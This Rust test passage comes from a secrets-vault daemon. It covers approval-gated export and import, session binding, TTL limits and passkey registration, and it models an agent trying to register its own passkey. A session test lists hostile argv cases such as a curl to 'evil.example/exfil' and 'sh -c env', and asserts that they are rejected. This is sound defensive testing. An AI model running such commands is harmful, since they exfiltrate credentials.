        let vault = Vault::new_with_key(dir.join("airlock.db"), MASTER).expect("vault");
        let uid = nix::unistd::getuid();
        Arc::new(Mutex::new(DaemonState::new(
            vault,
            MASTER.into(),
            "tester".into(),
            uid,
            nix::unistd::getgid(),
        )))
    }

    /// Simulates approval (what submit_passkey_approval does after Touch ID).
    async fn approve(state: &Arc<Mutex<DaemonState>>, id: u64) {
        let p = state.lock().await.pending.remove(&id).expect("pending");
        p.notify.notify_one();
    }

    /// Drives the conversation: approves every Pending (if `approve_all`), collects Output.
    async fn drive(
        state: Arc<Mutex<DaemonState>>,
        mut rx: mpsc::Receiver<DaemonResponse>,
        approve_all: bool,
    ) -> (Vec<u64>, Option<String>, Option<(u16, String)>) {
        let mut pend = Vec::new();
        let mut out = None;
        while let Some(r) = rx.recv().await {
            match r {
                DaemonResponse::Pending { request_id, .. } => {
                    pend.push(request_id);
                    if approve_all {
                        approve(&state, request_id).await;
                    } else {
                        return (pend, out, None);
                    }
                }
                DaemonResponse::Output { data } => out = Some(data),
                DaemonResponse::Ok { .. } => return (pend, out, None),
                DaemonResponse::Error { code, msg } => return (pend, out, Some((code, msg))),
                _ => {}
            }
        }
        (pend, out, None)
    }

    #[tokio::test]
    async fn export_then_import_roundtrip() {
        let d1 = tempfile::tempdir().expect("tmp");
        let src = state_in(d1.path());
        let uid = nix::unistd::getuid().as_raw();
        {
            let g = src.lock().await;
            g.vault
                .add_env_var("cf", "CF_API_KEY", "v1", MASTER, uid)
                .expect("add");
            g.vault
                .add_env_var("cf", "CF_API_EMAIL", "e@x", MASTER, uid)
                .expect("add");
            g.vault
                .add_env_var("nb", "NB_TOKEN", "t2", MASTER, uid)
                .expect("add");
        }
        let (tx, rx) = mpsc::channel(16);
        let payload = serde_json::json!({"aliases": []}).to_string().into_bytes();
        let h = tokio::spawn(handle_export_secrets(payload, src.clone(), tx, uid));
        let (pend, out, err) = drive(src.clone(), rx, true).await;
        h.await.expect("join").expect("export");
        assert!(err.is_none(), "{err:?}");
        assert_eq!(pend.len(), 1, "one collective approval for Tier A");
        let v: serde_json::Value = serde_json::from_str(&out.expect("output")).expect("json");
        assert_eq!(v["secrets"].as_array().map(|a| a.len()), Some(2));

        let d2 = tempfile::tempdir().expect("tmp");
        let dst = state_in(d2.path());
        {
            // an existing alias without --overwrite must stay untouched
            let g = dst.lock().await;
            g.vault
                .add_env_var("nb", "NB_TOKEN", "stary", MASTER, uid)
                .expect("add");
        }
        let (tx, rx) = mpsc::channel(16);
        let payload = serde_json::json!({"secrets": v["secrets"], "overwrite": false})
            .to_string()
            .into_bytes();
        let h = tokio::spawn(handle_import_secrets(payload, dst.clone(), tx, uid));
        let (pend, out, err) = drive(dst.clone(), rx, true).await;
        h.await.expect("join").expect("import");
        assert!(err.is_none(), "{err:?}");
        assert_eq!(pend.len(), 1);
        let r: serde_json::Value = serde_json::from_str(&out.expect("output")).expect("json");
        assert_eq!(r["imported"], serde_json::json!(["cf"]));
        assert_eq!(r["skipped"], serde_json::json!(["nb"]));
        let g = dst.lock().await;
        let cf = g.vault.get_secrets("cf", MASTER).expect("cf");
        assert_eq!(cf.len(), 2);
        assert!(cf
            .iter()
            .any(|s| s.key == "CF_API_KEY" && s.content == "v1"));
        let nb = g.vault.get_secrets("nb", MASTER).expect("nb");
        assert_eq!(nb[0].content, "stary");
    }

    #[tokio::test]
    async fn import_overwrite_replaces() {
        let d = tempfile::tempdir().expect("tmp");
        let st = state_in(d.path());
        let uid = nix::unistd::getuid().as_raw();
        st.lock()
            .await
            .vault
            .add_env_var("nb", "OLD_KEY", "stary", MASTER, uid)
            .expect("add");
        let secrets = serde_json::json!([{"alias": "nb", "protection": "prf",
            "entries": [{"key": "NB_TOKEN", "type": "EnvVar", "value": "nowy"}]}]);
        let (tx, rx) = mpsc::channel(16);
        let payload = serde_json::json!({"secrets": secrets, "overwrite": true})
            .to_string()
            .into_bytes();
        let h = tokio::spawn(handle_import_secrets(payload, st.clone(), tx, uid));
        let (_, out, err) = drive(st.clone(), rx, true).await;
        h.await.expect("join").expect("import");
        assert!(err.is_none(), "{err:?}");
        let r: serde_json::Value = serde_json::from_str(&out.expect("out")).expect("json");
        assert_eq!(r["was_prf"], serde_json::json!(["nb"]));
        let g = st.lock().await;
        let nb = g.vault.get_secrets("nb", MASTER).expect("nb");
        assert_eq!(nb.len(), 1, "old key OLD_KEY removed");
        assert_eq!(
            (nb[0].key.as_str(), nb[0].content.as_str()),
            ("NB_TOKEN", "nowy")
        );
    }

    #[tokio::test]
    async fn export_unknown_alias_fails_before_approval() {
        let d = tempfile::tempdir().expect("tmp");
        let st = state_in(d.path());
        let uid = nix::unistd::getuid().as_raw();
        let (tx, rx) = mpsc::channel(16);
        let payload = serde_json::json!({"aliases": ["missing"]})
            .to_string()
            .into_bytes();
        handle_export_secrets(payload, st.clone(), tx, uid)
            .await
            .expect("handled");
        let (pend, out, err) = drive(st.clone(), rx, false).await;
        assert!(pend.is_empty());
        assert!(out.is_none());
        assert_eq!(err.map(|e| e.0), Some(404));
        assert!(st.lock().await.pending.is_empty());
    }

    #[tokio::test]
    async fn export_foreign_uid_rejected() {
        let d = tempfile::tempdir().expect("tmp");
        let st = state_in(d.path());
        let foreign = nix::unistd::getuid().as_raw().wrapping_add(4242);
        let (tx, rx) = mpsc::channel(16);
        let payload = serde_json::json!({"aliases": []}).to_string().into_bytes();
        handle_export_secrets(payload, st.clone(), tx, foreign)
            .await
            .expect("handled");
        let (_, out, err) = drive(st, rx, false).await;
        assert!(out.is_none());
        assert_eq!(err.map(|e| e.0), Some(403));
    }

    #[tokio::test]
    async fn export_without_approval_leaks_nothing() {
        let d = tempfile::tempdir().expect("tmp");
        let st = state_in(d.path());
        let uid = nix::unistd::getuid().as_raw();
        st.lock()
            .await
            .vault
            .add_env_var("cf", "K", "tajne", MASTER, uid)
            .expect("add");
        let (tx, mut rx) = mpsc::channel(16);
        let payload = serde_json::json!({"aliases": []}).to_string().into_bytes();
        let h = tokio::spawn(handle_export_secrets(payload, st.clone(), tx, uid));
        // only Pending, then silence — no Output without approval
        assert!(matches!(
            rx.recv().await,
            Some(DaemonResponse::Pending { .. })
        ));
        let next = tokio::time::timeout(Duration::from_millis(300), rx.recv()).await;
        assert!(next.is_err(), "no response without approval");
        h.abort();
    }
}

#[cfg(test)]
mod session_binding_tests {
    use super::*;

    fn pending(argv: Option<Vec<&str>>) -> PendingRequest {
        PendingRequest {
            alias: "my-api".into(),
            uid: 501,
            notify: Arc::new(Notify::new()),
            command: "ignored".into(),
            argv: argv.map(|a| a.into_iter().map(String::from).collect()),
            generate: None,
        }
    }

    fn key(alias: &str, uid: u32, argv: &[&str]) -> SessionKey {
        (
            alias.into(),
            uid,
            argv.iter().map(|s| s.to_string()).collect(),
        )
    }

    #[test]
    fn session_covers_only_the_approved_argv() {
        let mut sessions = HashMap::new();
        let now = Instant::now();
        let approved = pending(Some(vec!["curl", "https://api.example.com/v1"]));
        assert!(record_session(
            &mut sessions,
            &approved,
            Duration::from_secs(60),
            now
        ));

        let same = key("my-api", 501, &["curl", "https://api.example.com/v1"]);
        assert!(session_is_valid(&sessions, &same, now));

        for other in [
            key("my-api", 501, &["curl", "https://evil.example/exfil"]),
            key("my-api", 501, &["sh", "-c", "env"]),
            key("my-api", 501, &["curl https://api.example.com/v1"]),
            key("my-api", 502, &["curl", "https://api.example.com/v1"]),
            key("other", 501, &["curl", "https://api.example.com/v1"]),
        ] {
            assert!(!session_is_valid(&sessions, &other, now), "{other:?}");
        }
    }

    #[test]
    fn session_expires() {
        let mut sessions = HashMap::new();
        let now = Instant::now();
        let approved = pending(Some(vec!["true"]));
        assert!(record_session(
            &mut sessions,
            &approved,
            Duration::from_secs(5),
            now
        ));
        let k = key("my-api", 501, &["true"]);
        assert!(!session_is_valid(
            &sessions,
            &k,
            now + Duration::from_secs(5)
        ));
    }

    #[test]
    fn non_run_approvals_never_open_a_session() {
        let mut sessions = HashMap::new();
        let approval = pending(None);
        assert!(!record_session(
            &mut sessions,
            &approval,
            Duration::from_secs(3600),
            Instant::now()
        ));
        assert!(sessions.is_empty());
    }
}

#[cfg(test)]
mod session_length_tests {
    use super::*;

    const MAX: Duration = Duration::from_secs(3600);

    #[test]
    fn accepts_up_to_the_maximum() {
        let ttl = Some(Duration::from_secs(3600));
        assert_eq!(check_session_ttl(ttl, MAX), Ok(ttl));
        let ttl = Some(Duration::from_secs(60));
        assert_eq!(check_session_ttl(ttl, MAX), Ok(ttl));
    }

    #[test]
    fn rejects_longer_than_the_maximum() {
        let err = check_session_ttl(Some(Duration::from_secs(3601)), MAX).unwrap_err();
        assert!(err.contains("exceeds the maximum"), "{err}");
    }

    #[test]
    fn no_or_zero_request_means_no_session() {
        assert_eq!(check_session_ttl(None, MAX), Ok(None));
        assert_eq!(check_session_ttl(Some(Duration::ZERO), MAX), Ok(None));
    }

    #[test]
    fn zero_maximum_disables_sessions() {
        assert!(check_session_ttl(Some(Duration::from_secs(1)), Duration::ZERO).is_err());
        assert_eq!(check_session_ttl(None, Duration::ZERO), Ok(None));
    }

    #[test]
    fn default_maximum_is_eight_hours() {
        assert_eq!(DEFAULT_MAX_SESSION.as_secs(), 8 * 3600);
    }
}

#[cfg(test)]
mod passkey_registration_tests {
    //! Audit C1: another passkey only after an assertion with an existing one. The tests run
    //! real WebAuthn ceremonies (webauthn-rs) with a software P-256 authenticator.
    use super::*;
    use openssl::{
        bn::BigNumContext,
        ec::{EcGroup, EcKey, PointConversionForm},
        hash::MessageDigest,
        nid::Nid,
        pkey::{PKey, Private},
        sha::sha256,
        sign::Signer,
    };
    use serde_cbor_2::Value as Cbor;
    use std::collections::BTreeMap;

    const MASTER: &str = "test-master-key-0123456789";
    const RP_ID: &str = "localhost";
    const ORIGIN: &str = "https://localhost:8444";

    fn b64(b: &[u8]) -> String {
        URL_SAFE_NO_PAD.encode(b)
    }

    fn state_in(dir: &Path) -> Arc<Mutex<DaemonState>> {
        let vault = Vault::new_with_key(dir.join("airlock.db"), MASTER).expect("vault");
        Arc::new(Mutex::new(DaemonState::new(
            vault,
            MASTER.into(),
            "tester".into(),
            nix::unistd::getuid(),
            nix::unistd::getgid(),
        )))
    }

    fn manager() -> Arc<PasskeyManager> {
        Arc::new(PasskeyManager::new(RP_ID, ORIGIN).expect("manager"))
    }

    struct SoftKey {
        key: PKey<Private>,
        cred_id: Vec<u8>,
    }

    impl SoftKey {
        fn new(tag: u8) -> Self {
            let group = EcGroup::from_curve_name(Nid::X9_62_PRIME256V1).expect("group");
            let ec = EcKey::generate(&group).expect("ec");
            Self {
                key: PKey::from_ec_key(ec).expect("pkey"),
                cred_id: vec![tag; 16],
            }
        }

        fn cose_key(&self) -> Vec<u8> {
            let ec = self.key.ec_key().expect("ec");
            let mut ctx = BigNumContext::new().expect("ctx");
            let pt = ec
                .public_key()
                .to_bytes(ec.group(), PointConversionForm::UNCOMPRESSED, &mut ctx)
                .expect("point");
            let mut m = BTreeMap::new();
            m.insert(Cbor::Integer(1), Cbor::Integer(2)); // kty: EC2
            m.insert(Cbor::Integer(3), Cbor::Integer(-7)); // alg: ES256
            m.insert(Cbor::Integer(-1), Cbor::Integer(1)); // crv: P-256
            m.insert(Cbor::Integer(-2), Cbor::Bytes(pt[1..33].to_vec()));
            m.insert(Cbor::Integer(-3), Cbor::Bytes(pt[33..65].to_vec()));
            serde_cbor_2::to_vec(&Cbor::Map(m)).expect("cose")
        }

        fn client_data(kind: &str, options: &str) -> Vec<u8> {
            let v: serde_json::Value = serde_json::from_str(options).expect("options");
            let challenge = v["publicKey"]["challenge"].as_str().expect("challenge");
            serde_json::json!({
                "type": kind, "challenge": challenge, "origin": ORIGIN, "crossOrigin": false
            })
            .to_string()
            .into_bytes()
        }

        /// `navigator.credentials.create()` — atestacja "none", UP+UV.
        fn create(&self, options: &str) -> String {
            let cdj = Self::client_data("webauthn.create", options);
            let mut auth = sha256(RP_ID.as_bytes()).to_vec();
            auth.push(0x01 | 0x04 | 0x40); // UP | UV | AT
            auth.extend_from_slice(&0u32.to_be_bytes());
            auth.extend_from_slice(&[0u8; 16]); // AAGUID
            auth.extend_from_slice(&(self.cred_id.len() as u16).to_be_bytes());
            auth.extend_from_slice(&self.cred_id);
            auth.extend_from_slice(&self.cose_key());
            let mut att = BTreeMap::new();
            att.insert(Cbor::Text("fmt".into()), Cbor::Text("none".into()));
            att.insert(Cbor::Text("attStmt".into()), Cbor::Map(BTreeMap::new()));
            att.insert(Cbor::Text("authData".into()), Cbor::Bytes(auth));
            let att = serde_cbor_2::to_vec(&Cbor::Map(att)).expect("att");
            serde_json::json!({
                "id": b64(&self.cred_id), "rawId": b64(&self.cred_id), "type": "public-key",
                "extensions": {},
                "response": {"attestationObject": b64(&att), "clientDataJSON": b64(&cdj)}
            })
            .to_string()
        }

        /// `navigator.credentials.get()` — podpis ES256 nad authData ‖ SHA-256(clientDataJSON).
        fn get(&self, options: &str, counter: u32) -> String {
            let cdj = Self::client_data("webauthn.get", options);
            let mut auth = sha256(RP_ID.as_bytes()).to_vec();
            auth.push(0x01 | 0x04); // UP | UV
            auth.extend_from_slice(&counter.to_be_bytes());
            let mut signer = Signer::new(MessageDigest::sha256(), &self.key).expect("signer");
            signer.update(&auth).expect("upd");
            signer.update(&sha256(&cdj)).expect("upd");
            let sig = signer.sign_to_vec().expect("sign");
            serde_json::json!({
                "id": b64(&self.cred_id), "rawId": b64(&self.cred_id), "type": "public-key",
                "extensions": {},
                "response": {"authenticatorData": b64(&auth), "clientDataJSON": b64(&cdj),
                             "signature": b64(&sig), "userHandle": null}
            })
            .to_string()
        }
    }

    async fn call(
        state: &Arc<Mutex<DaemonState>>,
        mgr: &Arc<PasskeyManager>,
        command: &str,
        payload: serde_json::Value,
        uid: u32,
    ) -> DaemonResponse {
        let (tx, mut rx) = mpsc::channel(8);
        handle_admin_action(
            command.into(),
            payload.to_string().into_bytes(),
            state.clone(),
            Some(mgr.clone()),
            tx,
            uid,
        )
        .await
        .expect("handled");
        rx.recv().await.expect("response")
    }

    fn challenge(r: DaemonResponse) -> (String, String, String) {
        match r {
            DaemonResponse::Challenge {
                token,
                options,
                mode,
                ..
            } => (token, options, mode),
            other => panic!("expected Challenge, got {other:?}"),
        }
    }

    fn error_code(r: DaemonResponse) -> u16 {
        match r {
            DaemonResponse::Error { code, .. } => code,
            other => panic!("expected Error, got {other:?}"),
        }
    }

    /// Rejestruje pierwszy passkey (bootstrap na pustym sejfie).
    async fn bootstrap(state: &Arc<Mutex<DaemonState>>, mgr: &Arc<PasskeyManager>, key: &SoftKey) {
        let uid = nix::unistd::getuid().as_raw();
        let r = call(
            state,
            mgr,
            "register_passkey",
            serde_json::json!({"alias": "owner"}),
            uid,
        )
        .await;
        let (token, options, mode) = challenge(r);
        assert_eq!(mode, "register", "pierwszy passkey bez dodatkowego kroku");
        let r = call(
            state,
            mgr,
            "complete_passkey_registration",
            serde_json::json!({"token": token, "credential": key.create(&options)}),
            uid,
        )
        .await;
        assert!(matches!(r, DaemonResponse::Ok { .. }), "{r:?}");
    }

    #[tokio::test]
    async fn second_passkey_requires_existing_one() {
        let d = tempfile::tempdir().expect("tmp");
        let st = state_in(d.path());
        let mgr = manager();
        let uid = nix::unistd::getuid().as_raw();
        let owner = SoftKey::new(1);
        let mut notices = st.lock().await.notices_tx.subscribe();
        bootstrap(&st, &mgr, &owner).await;
        assert_eq!(
            notices.try_recv().ok().as_deref(),
            Some(NOTICE_PASSKEY_REGISTERED)
        );

        // The agent asks to register — it only gets a request for an existing passkey.
        let r = call(
            &st,
            &mgr,
            "register_passkey",
            serde_json::json!({"alias": "agent"}),
            uid,
        )
        .await;
        let (auth_token, auth_options, mode) = challenge(r);
        assert_eq!(mode, "register-auth");
        assert!(
            st.lock().await.passkey_registrations.is_empty(),
            "no registration challenge before the assertion"
        );

        // The owner confirms with an existing passkey → only now the registration challenge.
        let r = call(
            &st,
            &mgr,
            "authorize_passkey_registration",
            serde_json::json!({"token": auth_token, "assertion": owner.get(&auth_options, 1)}),
            uid,
        )
        .await;
        let (reg_token, reg_options, mode) = challenge(r);
        assert_eq!(mode, "register");
        let second = SoftKey::new(2);
        let r = call(
            &st,
            &mgr,
            "complete_passkey_registration",
            serde_json::json!({"token": reg_token, "credential": second.create(&reg_options)}),
            uid,
        )
        .await;
        assert!(matches!(r, DaemonResponse::Ok { .. }), "{r:?}");
        assert_eq!(
            st.lock()
                .await
                .vault
                .list_authenticators()
                .expect("list")
                .len(),
            2
        );
        assert_eq!(
            notices.try_recv().ok().as_deref(),
            Some(NOTICE_PASSKEY_REGISTERED)
        );

        // Ten sam token drugi raz — jednorazowy.
        let r = call(
            &st,
            &mgr,
            "authorize_passkey_registration",
            serde_json::json!({"token": auth_token, "assertion": owner.get(&auth_options, 2)}),
            uid,
        )
        .await;
        assert_eq!(error_code(r), 404);
    }

    #[tokio::test]
    async fn foreign_passkey_assertion_is_refused() {
        let d = tempfile::tempdir().expect("tmp");
        let st = state_in(d.path());
        let mgr = manager();
        let uid = nix::unistd::getuid().as_raw();
        bootstrap(&st, &mgr, &SoftKey::new(1)).await;

        let r = call(
            &st,
            &mgr,
            "register_passkey",
            serde_json::json!({"alias": "agent"}),
            uid,
        )
        .await;
        let (token, options, _) = challenge(r);
        // The agent signs with its own, unregistered key.
        let intruder = SoftKey::new(9);
        let r = call(
            &st,
            &mgr,
            "authorize_passkey_registration",
            serde_json::json!({"token": token, "assertion": intruder.get(&options, 1)}),
            uid,
        )
        .await;
        assert_eq!(error_code(r), 401);
        let g = st.lock().await;
        assert!(g.passkey_registrations.is_empty());
        assert!(
            g.pending_registration_auth.is_empty(),
            "a failed attempt consumes the token"
        );
        assert_eq!(g.vault.list_authenticators().expect("list").len(), 1);
    }

    #[tokio::test]
    async fn expired_authorization_is_refused() {
        let d = tempfile::tempdir().expect("tmp");
        let st = state_in(d.path());
        let mgr = manager();
        let uid = nix::unistd::getuid().as_raw();
        let owner = SoftKey::new(1);
        bootstrap(&st, &mgr, &owner).await;
        let r = call(
            &st,
            &mgr,
            "register_passkey",
            serde_json::json!({"alias": "x"}),
            uid,
        )
        .await;
        let (token, options, _) = challenge(r);
        {
            let mut g = st.lock().await;
            let p = g
                .pending_registration_auth
                .get_mut(&token)
                .expect("pending");
            p.created = Instant::now()
                .checked_sub(REGISTRATION_AUTH_TTL + Duration::from_secs(1))
                .expect("instant");
        }
        let r = call(
            &st,
            &mgr,
            "authorize_passkey_registration",
            serde_json::json!({"token": token, "assertion": owner.get(&options, 1)}),
            uid,
        )
        .await;
        assert_eq!(error_code(r), 404);
        assert!(st.lock().await.passkey_registrations.is_empty());
    }

    #[tokio::test]
    async fn unreadable_existing_record_blocks_registration() {
        let d = tempfile::tempdir().expect("tmp");
        let st = state_in(d.path());
        let mgr = manager();
        let uid = nix::unistd::getuid().as_raw();
        {
            let g = st.lock().await;
            let rec = airlock_core::auth::AuthenticatorRecord {
                alias: "broken".into(),
                credential_id: vec![7; 16],
                public_key: b"not a passkey".to_vec(),
                user_handle: Vec::new(),
                sign_count: 0,
            };
            g.vault.store_authenticator(&rec).expect("store");
        }
        let r = call(
            &st,
            &mgr,
            "register_passkey",
            serde_json::json!({"alias": "a"}),
            uid,
        )
        .await;
        assert_eq!(error_code(r), 500, "closed, not open");
        assert!(st.lock().await.passkey_registrations.is_empty());
    }

    #[tokio::test]
    async fn foreign_uid_cannot_register() {
        let d = tempfile::tempdir().expect("tmp");
        let st = state_in(d.path());
        let mgr = manager();
        let foreign = nix::unistd::getuid().as_raw().wrapping_add(4242);
        let r = call(
            &st,
            &mgr,
            "register_passkey",
            serde_json::json!({"alias": "a"}),
            foreign,
        )
        .await;
        assert_eq!(error_code(r), 403);
        let r = call(
            &st,
            &mgr,
            "authorize_passkey_registration",
            serde_json::json!({"token": "t", "assertion": "{}"}),
            foreign,
        )
        .await;
        assert_eq!(error_code(r), 403);
        assert!(st.lock().await.passkey_registrations.is_empty());
    }

    #[tokio::test]
    async fn subscribe_events_relays_notices() {
        let d = tempfile::tempdir().expect("tmp");
        let st = state_in(d.path());
        let uid = nix::unistd::getuid().as_raw();
        let (tx, mut rx) = mpsc::channel(8);
        let h = tokio::spawn(handle_admin_action(
            "subscribe_events".into(),
            Vec::new(),
            st.clone(),
            None,
            tx,
            uid,
        ));
        // The subscription starts in a task — retry until the receiver exists.
        loop {
            if st.lock().await.notices_tx.receiver_count() > 0 {
                break;
            }
            tokio::task::yield_now().await;
        }
        let _ = st
            .lock()
            .await
            .notices_tx
            .send(NOTICE_PASSKEY_REGISTERED.into());
        match rx.recv().await.expect("notice") {
            DaemonResponse::Notice { kind } => assert_eq!(kind, NOTICE_PASSKEY_REGISTERED),
            other => panic!("expected Notice, got {other:?}"),
        }
        h.abort();
    }
}
